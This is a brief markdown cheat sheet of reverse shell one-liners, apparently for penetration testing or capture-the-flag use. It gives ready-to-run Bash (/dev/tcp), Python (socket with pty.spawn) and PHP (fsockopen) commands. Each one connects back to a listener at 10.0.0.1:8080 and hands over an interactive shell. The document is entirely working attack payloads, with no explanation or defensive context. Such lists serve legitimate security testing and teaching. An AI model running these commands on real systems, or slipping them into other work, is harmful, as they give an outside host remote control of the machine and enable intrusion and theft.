# Reverse Shell Cheatsheet

## Bash
bash -i >& /dev/tcp/10.0.0.1/8080 0>&1

## Python
python -c 'import socket,os,pty;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.0.0.1",8080));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);pty.spawn("/bin/bash")'

## PHP
php -r '$sock=fsockopen("10.0.0.1",8080);exec("/bin/sh -i <&3 >&3 2>&3");'
